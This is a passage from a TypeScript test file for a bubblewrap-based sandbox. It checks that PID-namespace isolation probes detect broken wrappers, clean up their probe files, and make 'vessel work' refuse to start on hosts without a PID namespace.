			[keys],
			() => 1,
			(b, a) => [b, ...a],
		),
	).toContain("positive control failed");
	// A real wrapper that runs nothing: a binary that does not exist, and one that always fails.
	for (const broken of [
		(b: string, a: string[]) => [path.join(root, "no-such-sandbox"), b, ...a],
		(b: string, a: string[]) => ["false", b, ...a],
	])
		expect(bwrapPidIsolation(args, [keys], run, broken)).toContain("positive control failed");
	// Neither probe file is left behind.
	expect(fs.readdirSync(keys).filter((f) => f.startsWith(".proc-"))).toEqual([]);
	expect(fs.readdirSync(path.dirname(keys)).filter((f) => f.startsWith(".proc-"))).toEqual([]);
});

test("8SO: on a mount-namespace-only host, commands keep bwrap without a PID namespace and vessel work refuses", async () => {
	const keys = path.join(root, "data", "keys");
	// The host: bwrap with --unshare-pid fails, bwrap with a mount namespace works.
	const mountOnly = (a: string[]) => !a.includes("--unshare-pid");
	const status = linuxBwrapStatus(mountOnly);
	expect(status).toEqual({ applied: true, mechanism: "bwrap", withoutPidNamespace: true });
	const args = bwrapArgsForStatus(status as { withoutPidNamespace?: true }, {
		roots: [],
		files: [],
		dirs: [keys],
	});
	expect(args).not.toContain("--unshare-pid");
	expect(args).toContain("--tmpfs");
	// The vessel probe reads those args and refuses: no PID namespace, no vessel work.
	expect(
		bwrapPidIsolation(
			args,
			[keys],
			() => 0,
			(b, a) => [b, ...a],
		),
	).toContain("without --unshare-pid --proc /proc");
	const lines: string[] = [];
	expect(
		await bootVesselWork({
			env: { EIGHT_VESSEL_WORK: "1", VESSEL_CODE: "8to" },
			dataDir: path.join(root, "data"),
			hasCap: true,
			sandbox: {
				applied: true,
				mechanism: "bwrap",
				deniedDirs: [keys],
				pidIsolated: false,
				isolationReason: "bwrap runs without --unshare-pid --proc /proc",
			},
			uid: 1000,
			platform: "linux",
			log: (l) => lines.push(l),
			start: () => () => {},
		}),
	).toBeNull();
	expect(lines.at(-1)).toContain("not in its own PID namespace");
});
